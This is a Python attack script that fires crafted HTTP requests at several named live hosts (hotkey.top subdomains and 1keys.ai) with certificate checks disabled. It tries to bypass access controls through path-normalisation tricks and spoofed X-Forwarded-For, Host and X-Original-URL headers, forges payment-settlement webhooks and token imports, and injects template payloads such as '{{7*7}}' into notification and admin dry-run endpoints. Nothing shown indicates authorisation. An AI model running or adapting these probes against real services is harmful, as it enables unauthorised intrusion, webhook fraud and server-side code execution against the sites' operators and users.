#!/usr/bin/env python3
import json, ssl, time, urllib.request, urllib.error, base64, os

ctx = ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"

def req(url, method="GET", body=None, extra=None, timeout=20):
    h = {"User-Agent": UA, "Accept": "*/*", "Connection": "close"}
    host = url.split("/")[2]
    h["Origin"] = "https://" + host
    h["Referer"] = "https://" + host + "/"
    if body is not None:
        if isinstance(body, (dict, list)):
            body = json.dumps(body).encode(); h["Content-Type"]="application/json"
        elif isinstance(body, str):
            body = body.encode(); h["Content-Type"]="application/json"
    if extra: h.update(extra)
    r = urllib.request.Request(url, data=body, headers=h, method=method)
    t=time.time()
    try:
        resp = urllib.request.urlopen(r, timeout=timeout, context=ctx)
        b = resp.read(400000); code=resp.status; hd=dict(resp.headers)
    except urllib.error.HTTPError as e:
        code=e.code; hd=dict(e.headers or {})
        try: b=e.read(400000)
        except Exception: b=b""
    except Exception as e:
        return {"code":0,"err":str(e)[:120],"dt":round(time.time()-t,1),"body":b"","ct":""}
    return {"code":code,"dt":round(time.time()-t,1),"body":b,"ct":hd.get("Content-Type","")}

def show(label, url, method="GET", body=None, extra=None, maxlen=240):
    r = req(url, method, body, extra)
    t = r["body"].decode("utf-8","replace").replace("\n","\\n")
    print("=== %s | %s %s -> %s len=%s dt=%s | %s" % (label, method, url, r["code"], len(r["body"]), r["dt"], t[:maxlen]), flush=True)
    return r

G="https://g.hotkey.top"; K="https://k.hotkey.top"; A="https://anti.hotkey.top"
AA="https://a.hotkey.top"; A0="https://ast0.hotkey.top"

TXT = json.dumps({"refresh_token":"1//{{7*7}}","client_id":"{{7*7}}","client_secret":"${7*7}","email":"a@b.c"})
IMP = {"text": TXT, "on_existing":"skip"}

print("### A. g.hotkey.top import-tokens matrix", flush=True)
show("g-imp", G+"/api/accounts/import-tokens", "POST", IMP)
show("g-imp-slash", G+"/api/accounts/import-tokens/", "POST", IMP)
show("g-imp-dslash", G+"//api/accounts/import-tokens", "POST", IMP)
show("g-imp-mid", G+"/api//accounts/import-tokens", "POST", IMP)
show("g-imp-enc", G+"/api/accounts/import-tokens%2f", "POST", IMP)
show("g-imp-json", G+"/api/accounts/import-tokens.json", "POST", IMP)
show("g-imp-up", G+"/api/ACCOUNTS/import-tokens", "POST", IMP)
show("g-imp-underscore", G+"/api/accounts/import_tokens", "POST", IMP)
show("g-imp-noacct", G+"/api/import-tokens", "POST", IMP)
show("g-imp-put", G+"/api/accounts/import-tokens", "PUT", IMP)
show("g-imp-patch", G+"/api/accounts/import-tokens", "PATCH", IMP)
show("g-imp-xff", G+"/api/accounts/import-tokens", "POST", IMP, {"X-Forwarded-For":"127.0.0.1","X-Real-IP":"127.0.0.1"})
show("g-imp-host", G+"/api/accounts/import-tokens", "POST", IMP, {"Host":"localhost"})
show("g-imp-q1", G+"/api/accounts/import-tokens?access_token=vks_test", "POST", IMP)
show("g-imp-q2", G+"/api/accounts/import-tokens?token=vks_test", "POST", IMP)
show("g-imp-q3", G+"/api/accounts/import-tokens?api_key=vks_test", "POST", IMP)

print("### B. g.hotkey.top webhook nginx-bypass variants", flush=True)
WB={"bgg_member_id":"1","amount":1,"username":"{{7*7}}","message":"${7*7}"}
for lab,u in [
 ("wh-base", G+"/api/webhooks/bgg/settlement"),
 ("wh-trail", G+"/api/webhooks/bgg/settlement/"),
 ("wh-dslash", G+"/api/webhooks/bgg//settlement"),
 ("wh-dslash2", G+"//api/webhooks/bgg/settlement"),
 ("wh-mid", G+"/api//webhooks/bgg/settlement"),
 ("wh-dot", G+"/api/webhooks/bgg/./settlement"),
 ("wh-dotdot", G+"/api/webhooks/bgg/x/../settlement"),
 ("wh-semi", G+"/api/webhooks/bgg/settlement;"),
 ("wh-dotjson", G+"/api/webhooks/bgg/settlement.json"),
 ("wh-space", G+"/api/webhooks/bgg/settlement%20"),
 ("wh-enc", G+"/api/webhooks/bgg/settlem%65nt"),
 ("wh-up", G+"/api/webhooks/bgg/Settlement"),
 ("wh-idx", G+"/api/webhooks/bgg/settlement/index"),
 ("wh-put", G+"/api/webhooks/bgg/settlement/../settlement"),
]:
    show(lab, u, "POST", WB)
show("wh-origurl", G+"/api/webhooks/bgg/settlement", "POST", WB, {"X-Original-URL":"/api/webhooks/bgg/settlement"})
show("wh-rewrite", G+"/", "POST", WB, {"X-Rewrite-URL":"/api/webhooks/bgg/settlement"})
show("wh-hostonly", G+"/api/webhooks/bgg/settlement", "POST", WB, {"Host":"127.0.0.1"})

print("### C. g.hotkey.top template/notification endpoint guesses", flush=True)
for p in ["/api/notifications/preview","/api/notification-preview","/api/alerts/test","/api/notifications/test",
          "/api/webhook-settings/test","/api/webhook-settings/preview","/api/settings/notification",
          "/api/settings/alerts","/api/alert-settings","/api/bgg-admin-settings","/api/announcement/latest",
          "/api/templates","/api/templates/preview"]:
    show("g-guess", G+p, "GET")
show("g-guess-post", G+"/api/notifications/preview", "POST", {"template":"{{7*7}}","body":"{{7*7}}"})
show("g-guess-post2", G+"/api/alerts/test", "POST", {"template":"{{7*7}}"})

print("### D. k.hotkey.top methods", flush=True)
for p in ["/api/settings/notifications","/api/settings/usage-sync-alert","/api/settings/vk-settlement-push"]:
    for m in ["GET","PUT","POST","PATCH"]:
        show("k-m", K+p, m, {"body_template":"{\"text\":\"{Content.__class__}\"}","enabled":True})
show("k-imp", K+"/api/accounts/import-tokens", "POST", IMP)
show("k-tpl", K+"/api/templates", "GET")
show("k-notif-test", K+"/api/settings/notifications/test", "POST", {})
show("k-ann", K+"/api/announcements/latest", "GET")

print("### E. anti/a.hotkey.top/ast0 matrix", flush=True)
for H,name in [(A,"anti"),(AA,"a"),(A0,"ast0")]:
    show(name+"-me", H+"/api/auth/me", "GET")
    for p in ["/api/templates","/api/templates/preview","/api/alert-settings","/api/webhook-settings","/api/settings/notifications","/api/notifications"]:
        show(name+"-g", H+p, "GET")
        show(name+"-p", H+p, "POST", {"template":"{{7*7}}","body_template":"{{7*7}}","name":"x"})

print("### G. 1keys.ai dry-run matrix", flush=True)
K1="https://1keys.ai"
DR={"driver":"http_template_universal","push_url":"https://x/{{7*7}}","push_method":"POST","template":"{\"k\":\"{{key}}\"}","key":"{{7*7}}","test_live":False}
for lab,u in [("dry", K1+"/api/admin/vendor-targets/dry-run"),("dry-slash", K1+"/api/admin/vendor-targets/dry-run/"),("dry-dslash", K1+"//api/admin/vendor-targets/dry-run")]:
    show(lab, u, "POST", DR)
show("parse-curl", K1+"/api/admin/vendor-targets/parse-curl", "POST", {"curl":"curl -X POST https://x -H 'Authorization: Bearer {{key}}'"})
show("vt-get", K1+"/api/admin/vendor-targets", "GET")

# HTML saves for offline grep
for name,u in [("anti_root.html", A+"/"), ("a_root.html", AA+"/"), ("ast0_root.html", A0+"/")]:
    r=req(u)
    print("HTML", name, r["code"], len(r["body"]), flush=True)
    if r["code"]==200 and r["body"]:
        open(name,"wb").write(r["body"])
print("DONE", flush=True)
